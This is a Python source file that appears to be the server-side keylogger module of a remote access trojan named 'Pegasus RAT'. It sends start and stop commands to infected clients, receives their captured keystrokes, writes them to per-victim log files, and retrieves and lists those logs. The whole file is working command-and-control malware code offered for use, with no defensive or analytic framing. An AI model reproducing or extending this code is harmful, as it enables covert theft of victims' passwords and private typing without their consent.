#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Pegasus RAT Keylogger Module

File: keylogger.py
Author: Pegasus Team
Description: Server-side keylogger module for Pegasus RAT
"""

import os
import time
import logging
from datetime import datetime

logger = logging.getLogger("pegasus_server.modules.keylogger")

class KeyloggerModule:
    """Server-side keylogger module for Pegasus RAT"""
    
    def __init__(self, server):
        """Initialize the keylogger module
        
        Args:
            server: The server instance
        """
        self.server = server
        self.active_clients = {}  # client_id -> log_file_path
        self.logs_dir = os.path.join(os.path.dirname(os.path.dirname(__file__)), "logs", "keylogger")
        
        # Create logs directory if it doesn't exist
        os.makedirs(self.logs_dir, exist_ok=True)
        
        logger.info("Keylogger module initialized")
    
    def start(self, client_id):
        """Start keylogging for a client
        
        Args:
            client_id: The client ID
            
        Returns:
            bool: True if successful, False otherwise
        """
        try:
            if client_id in self.active_clients:
                logger.warning(f"Keylogger already active for client {client_id}")
                return False
            
            # Create a log file for the client
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            log_file = os.path.join(self.logs_dir, f"keylog_{client_id}_{timestamp}.txt")
            
            # Send command to client to start keylogging
            command = {
                "module": "keylogger",
                "action": "start",
                "log_id": f"{client_id}_{timestamp}"
            }
            
            if self.server.send_command(client_id, command):
                # Record the active keylogger
                self.active_clients[client_id] = log_file
                
                # Initialize the log file
                with open(log_file, "w") as f:
                    f.write(f"Keylogger started for client {client_id} at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
                
                logger.info(f"Keylogger started for client {client_id}")
                return True
            else:
                logger.error(f"Failed to start keylogger for client {client_id}")
                return False
        except Exception as e:
            logger.error(f"Error starting keylogger for client {client_id}: {str(e)}")
            return False
    
    def stop(self, client_id):
        """Stop keylogging for a client
        
        Args:
            client_id: The client ID
            
        Returns:
            bool: True if successful, False otherwise
        """
        try:
            if client_id not in self.active_clients:
                logger.warning(f"Keylogger not active for client {client_id}")
                return False
            
            # Send command to client to stop keylogging
            command = {
                "module": "keylogger",
                "action": "stop"
            }
            
            if self.server.send_command(client_id, command):
                # Get the log file path
                log_file = self.active_clients[client_id]
                
                # Update the log file
                with open(log_file, "a") as f:
                    f.write(f"\n\nKeylogger stopped for client {client_id} at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
                
                # Remove the client from active clients
                del self.active_clients[client_id]
                
                logger.info(f"Keylogger stopped for client {client_id}")
                return True
            else:
                logger.error(f"Failed to stop keylogger for client {client_id}")
                return False
        except Exception as e:
            logger.error(f"Error stopping keylogger for client {client_id}: {str(e)}")
            return False
    
    def process_keylog_data(self, client_id, data):
        """Process keylog data from a client
        
        Args:
            client_id: The client ID
            data: The keylog data
            
        Returns:
            bool: True if successful, False otherwise
        """
        try:
            if client_id not in self.active_clients:
                logger.warning(f"Received keylog data for inactive client {client_id}")
                return False
            
            # Get the log file path
            log_file = self.active_clients[client_id]
            
            # Append the data to the log file
            with open(log_file, "a") as f:
                f.write(data)
            
            logger.debug(f"Processed keylog data for client {client_id}")
            return True
        except Exception as e:
            logger.error(f"Error processing keylog data for client {client_id}: {str(e)}")
            return False
    
    def get_logs(self, client_id):
        """Get keylogger logs for a client
        
        Args:
            client_id: The client ID
            
        Returns:
            str: The log content, or None if not found
        """
        try:
            # Check if the client has an active keylogger
            if client_id in self.active_clients:
                log_file = self.active_clients[client_id]
                
                # Read the log file
                with open(log_file, "r") as f:
                    return f.read()
            else:
                # Check for previous logs
                logs = []
                for filename in os.listdir(self.logs_dir):
                    if filename.startswith(f"keylog_{client_id}_"):
                        log_path = os.path.join(self.logs_dir, filename)
                        logs.append((os.path.getmtime(log_path), log_path))
                
                if logs:
                    # Sort by modification time (newest first)
                    logs.sort(reverse=True)
                    
                    # Read the most recent log file
                    with open(logs[0][1], "r") as f:
                        return f.read()
                
                logger.warning(f"No keylogger logs found for client {client_id}")
                return None
        except Exception as e:
            logger.error(f"Error getting keylogger logs for client {client_id}: {str(e)}")
            return None
    
    def list_logs(self, client_id=None):
        """List keylogger logs
        
        Args:
            client_id: The client ID, or None for all clients
            
        Returns:
            list: List of log files
        """
        try:
            logs = []
            
            for filename in os.listdir(self.logs_dir):
                if filename.startswith("keylog_"):
                    if client_id is None or filename.startswith(f"keylog_{client_id}_"):
                        log_path = os.path.join(self.logs_dir, filename)
                        mtime = os.path.getmtime(log_path)
                        size = os.path.getsize(log_path)
                        
                        # Extract client ID and timestamp from filename
                        parts = filename.split("_")
                        if len(parts) >= 3:
                            client_id = parts[1]
                            timestamp = "_".join(parts[2:]).replace(".txt", "")
                            
                            logs.append({
                                "client_id": client_id,
                                "timestamp": timestamp,
                                "path": log_path,
                                "size": size,
                                "mtime": mtime,
                                "mtime_str": datetime.fromtimestamp(mtime).strftime("%Y-%m-%d %H:%M:%S")
                            })
            
            # Sort by modification time (newest first)
            logs.sort(key=lambda x: x["mtime"], reverse=True)
            
            return logs
        except Exception as e:
            logger.error(f"Error listing keylogger logs: {str(e)}")
            return []